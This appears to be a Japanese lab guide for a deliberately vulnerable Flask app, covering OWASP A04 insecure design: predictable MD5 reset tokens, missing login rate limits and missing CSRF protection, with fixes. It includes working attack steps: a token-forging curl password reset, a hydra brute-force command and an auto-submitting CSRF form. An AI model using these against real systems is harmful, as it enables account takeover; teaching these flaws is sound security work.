# A04: Insecure Design（安全でない設計）

## 概要
- **OWASP参照**: https://owasp.org/Top10/A04_2021-Insecure_Design/
- **CWE**: CWE-640 (Weak Password Recovery), CWE-307 (No Rate Limit), CWE-352 (CSRF)
- **リスクレベル**: High

## 脆弱性の場所

### 1. 予測可能なパスワードリセットトークン
- **ファイル**: `blueprints/auth.py` — `reset_password()`
- **grepパターン**: `grep -n "md5.*email" blueprints/auth.py`

### 2. レート制限なし
- **ファイル**: `blueprints/auth.py` — `login()`

### 3. CSRF保護なし
- **ファイル**: `blueprints/board.py` — 全POSTルート

## ブラックボックステスト

### 予測可能なリセットトークン
```bash
python3 -c "import hashlib; print(hashlib.md5(b'admin@vulncorp.local').hexdigest())"
curl "http://target:5000/reset-password?token=<hash>" -X POST -d "new_password=hacked"
```

### ブルートフォース
```bash
hydra -l admin -P /usr/share/wordlists/rockyou.txt 192.168.56.10 \
  http-post-form "/login:username=^USER^&password=^PASS^:正しくありません"
```

### CSRF
```html
<form action="http://target:5000/board/post/new" method="POST" id="csrf">
  <input type="hidden" name="title" value="CSRFテスト">
  <input type="hidden" name="content" value="CSRF攻撃で作成">
</form>
<script>document.getElementById('csrf').submit();</script>
```

## 修正済みコード

```python
# 安全なトークン
import secrets
token = secrets.token_urlsafe(32)

# レート制限
from flask_limiter import Limiter
@limiter.limit("5/minute")
def login(): ...

# CSRF保護
from flask_wtf.csrf import CSRFProtect
csrf = CSRFProtect(app)
```

## セキュリティ原則
- **パスワードリセットトークンは暗号学的に安全な乱数を使用**
- **認証エンドポイントにはレート制限を設ける**
- **状態変更リクエストにはCSRFトークンを使用**
